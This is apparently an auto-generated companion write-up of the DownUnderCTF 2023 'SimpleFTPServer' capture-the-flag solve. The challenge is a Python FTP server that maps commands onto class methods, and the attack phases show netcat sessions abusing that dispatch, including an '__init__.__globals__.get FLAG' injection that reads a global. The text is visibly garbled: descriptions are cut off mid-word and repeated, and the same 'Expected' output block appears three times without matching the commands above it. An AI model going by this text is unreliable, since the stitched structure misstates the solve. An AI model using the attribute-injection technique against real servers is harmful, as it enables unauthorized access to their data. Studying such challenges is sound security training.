# SimpleFTPServer

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CC95B916D95EC0D4`
> Repository: downunderctf/Challenges_2023_Public
> Original path: misc/simple-ftp-server/solve/solve.md
> Source: https://github.com/downunderctf/Challenges_2023_Public/blob/b48f83db2984bc7fa2ec7879a32d7efb1be8d333/misc/simple-ftp-server/solve/solve.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Challenges 2023 Public
**Difficulty:** 

## Description

This challenge is based on an old python gist I found a while ago whilst trying to setup a basic, short-lived FTP server. It has an unusual approach to dealing with the extensible nature of FTP... by tying it to the extensible nature of a Python class. That is, all the FTP commands (i.e. USER, PASS, PWD) were methods on the python class named identically (i.e. USER(), PASS(), PWD()) which when called recieved the user's full data string minus the original command. So, if an FTP user called the command: The python script would effectively call: Interesting approach, right? In any other language this might be a clever way to do it. Though not so in python, where everything is an object and eve

## Concept

This challenge is based on an old python gist I found a while ago whilst trying to setup a basic, short-lived FTP server. It has an unusual approach to dealing with the extensible nature of FTP... by tying it to the extensible nature of a Python class. That is, all the FTP commands (i.e. USER, PASS, PWD) were methods on the python class named identically (i.e. USER(), PASS(), PWD()) which when called recieved the user's full data string minus the original command. So, if an FTP user called the command: The python script would effectively call: Interesting approach, right? In any other language this might be a clever way to do it. Though not so in python, where everything is an object and eve

## Objective

Reproduce the documented solution for SimpleFTPServer and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- Background (command 2)
- Attack
- Attack (command 2)

## Tools

netcat, python, file

## Phases

### analysis: Background

This challenge is based on an old python gist I found a while ago whilst trying to setup a basic, short-lived FTP server. It has an unusual approach to dealing with the extensible nature of FTP... by tying it to the extensible nature of a Python class. That is, all the FTP commands (i.e. USER, PASS, PWD) were methods on the python class named identically (i.e. USER(), PASS(), PWD()) which when called recieved the user's full data string minus the original command. So, if an FTP user called the c

Documented artifact:
USER anonymous

### analysis: Background (command 2)

This challenge is based on an old python gist I found a while ago whilst trying to setup a basic, short-lived FTP server. It has an unusual approach to dealing with the extensible nature of FTP... by tying it to the extensible nature of a Python class. That is, all the FTP commands (i.e. USER, PASS, PWD) were methods on the python class named identically (i.e. USER(), PASS(), PWD()) which when called recieved the user's full data string minus the original command. So, if an FTP user called the c

```python
FTPServerThread.USER("anonymous")
```

### exploitation: Attack

From the attacker's view: First things first, find the flag location. Now we don't know what the username & password is, but it doesn't matter because it still seems to work regardless. Looking around the file system, we find and interesting folder - /chal, which has two files flag.txt and pwn. Sweet! Let's download flag.txt. Damn, not quite. Ok, well what's pwn then? NOTE: Since this isn't a normal FTP server it won't download via the usual FTP method of creating a second socket and sending it

Documented artifact:
~ nc localhost 1337
220 vsFTPd (v2.3.4) ready...
USER anonymous
331 OK.
PASS anonymous
530 Incorrect.
AAaaaa
500 Sorry. 'FTPServerThread' object has no attribute 'AAaaaa'

**Expected:** ~ nc localhost 1337
220 vsFTPd (v2.3.4) ready...
LIST
150 Here comes the directory listing.
drwxr-xr-x 1 user group 4096 Aug 04 02:02 usr
drwxr-xr-x 1 user group 4096 Aug 04 02:06 lib64
drwxr-xr-x 1 user group 4096 Aug 21 01:13 lib
drwxr-xr-x 1 user group 4096 Aug 21 01:14 bin
drwxr-xr-x 1 user group 4096 Aug 21 01:12 kctf
drwxr-xr-x 1 user group 4096 Aug 22 00:28 chal
226 Directory send OK.
CWD chal
250 OK.
LIST
150 Here comes the directory listing.
-rwxr-xr-x 1 user group 7151 Aug 22 00:28 pwn
-rw-r--r-- 1 user group 27 Aug 20 00:25 flag.txt
226 Directory send OK.
RETR flag.txt
150 Opening data connection.
226 Transfer complete.
<REDACTED_FLAG>'t feel like giving that up yet. ;)
...
RETR pwn
150 Opening data connection.
226 Transfer complete.
#!/usr/bin/env python3
# Adapted from: https://gist.github.com/ZoeS17/467387af22de19c028f0430dcfc5ada8#file-ftpserver-py-L83
# FTP spec comments borrowed from Wikipedia

import os,time,operator,sys
allow_delete = False
local_ip = '0.0.0.0'
[... snip ...]
...
__init__ param1 param 2
500 Sorry. FTPServerThread.__init__() takes 1 positional argument but 2 were given
...
➜  ~ python3
Python 3.11.4 (main, Jun 20 2023, 16:59:59) [Clang

### exploitation: Attack (command 2)

From the attacker's view: First things first, find the flag location. Now we don't know what the username & password is, but it doesn't matter because it still seems to work regardless. Looking around the file system, we find and interesting folder - /chal, which has two files flag.txt and pwn. Sweet! Let's download flag.txt. Damn, not quite. Ok, well what's pwn then? NOTE: Since this isn't a normal FTP server it won't download via the usual FTP method of creating a second socket and sending it

Documented artifact:
➜  ~ nc localhost 1337
220 vsFTPd (v2.3.4) ready...
__init__
500 Sorry. FTPServerThread.__init__() takes 1 positional argument but 2 were given

**Expected:** ~ nc localhost 1337
220 vsFTPd (v2.3.4) ready...
LIST
150 Here comes the directory listing.
drwxr-xr-x 1 user group 4096 Aug 04 02:02 usr
drwxr-xr-x 1 user group 4096 Aug 04 02:06 lib64
drwxr-xr-x 1 user group 4096 Aug 21 01:13 lib
drwxr-xr-x 1 user group 4096 Aug 21 01:14 bin
drwxr-xr-x 1 user group 4096 Aug 21 01:12 kctf
drwxr-xr-x 1 user group 4096 Aug 22 00:28 chal
226 Directory send OK.
CWD chal
250 OK.
LIST
150 Here comes the directory listing.
-rwxr-xr-x 1 user group 7151 Aug 22 00:28 pwn
-rw-r--r-- 1 user group 27 Aug 20 00:25 flag.txt
226 Directory send OK.
RETR flag.txt
150 Opening data connection.
226 Transfer complete.
<REDACTED_FLAG>'t feel like giving that up yet. ;)
...
RETR pwn
150 Opening data connection.
226 Transfer complete.
#!/usr/bin/env python3
# Adapted from: https://gist.github.com/ZoeS17/467387af22de19c028f0430dcfc5ada8#file-ftpserver-py-L83
# FTP spec comments borrowed from Wikipedia

import os,time,operator,sys
allow_delete = False
local_ip = '0.0.0.0'
[... snip ...]
...
__init__ param1 param 2
500 Sorry. FTPServerThread.__init__() takes 1 positional argument but 2 were given
...
➜  ~ python3
Python 3.11.4 (main, Jun 20 2023, 16:59:59) [Clang

### exploitation: Attack (command 3)

From the attacker's view: First things first, find the flag location. Now we don't know what the username & password is, but it doesn't matter because it still seems to work regardless. Looking around the file system, we find and interesting folder - /chal, which has two files flag.txt and pwn. Sweet! Let's download flag.txt. Damn, not quite. Ok, well what's pwn then? NOTE: Since this isn't a normal FTP server it won't download via the usual FTP method of creating a second socket and sending it

```bash
➜  ~ nc localhost 1337
220 vsFTPd (v2.3.4) ready...
__init__.__globals__.get FLAG
<REDACTED_FLAG>
```

**Expected:** ~ nc localhost 1337
220 vsFTPd (v2.3.4) ready...
LIST
150 Here comes the directory listing.
drwxr-xr-x 1 user group 4096 Aug 04 02:02 usr
drwxr-xr-x 1 user group 4096 Aug 04 02:06 lib64
drwxr-xr-x 1 user group 4096 Aug 21 01:13 lib
drwxr-xr-x 1 user group 4096 Aug 21 01:14 bin
drwxr-xr-x 1 user group 4096 Aug 21 01:12 kctf
drwxr-xr-x 1 user group 4096 Aug 22 00:28 chal
226 Directory send OK.
CWD chal
250 OK.
LIST
150 Here comes the directory listing.
-rwxr-xr-x 1 user group 7151 Aug 22 00:28 pwn
-rw-r--r-- 1 user group 27 Aug 20 00:25 flag.txt
226 Directory send OK.
RETR flag.txt
150 Opening data connection.
226 Transfer complete.
<REDACTED_FLAG>'t feel like giving that up yet. ;)
...
RETR pwn
150 Opening data connection.
226 Transfer complete.
#!/usr/bin/env python3
# Adapted from: https://gist.github.com/ZoeS17/467387af22de19c028f0430dcfc5ada8#file-ftpserver-py-L83
# FTP spec comments borrowed from Wikipedia

import os,time,operator,sys
allow_delete = False
local_ip = '0.0.0.0'
[... snip ...]
...
__init__ param1 param 2
500 Sorry. FTPServerThread.__init__() takes 1 positional argument but 2 were given
...
➜  ~ python3
Python 3.11.4 (main, Jun 20 2023, 16:59:59) [Clang

## Source

- Repository: `downunderctf/Challenges_2023_Public`
- Path: `misc/simple-ftp-server/solve/solve.md`
- Commit: `b48f83db2984bc7fa2ec7879a32d7efb1be8d333`
- URL: https://github.com/downunderctf/Challenges_2023_Public/blob/b48f83db2984bc7fa2ec7879a32d7efb1be8d333/misc/simple-ftp-server/solve/solve.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
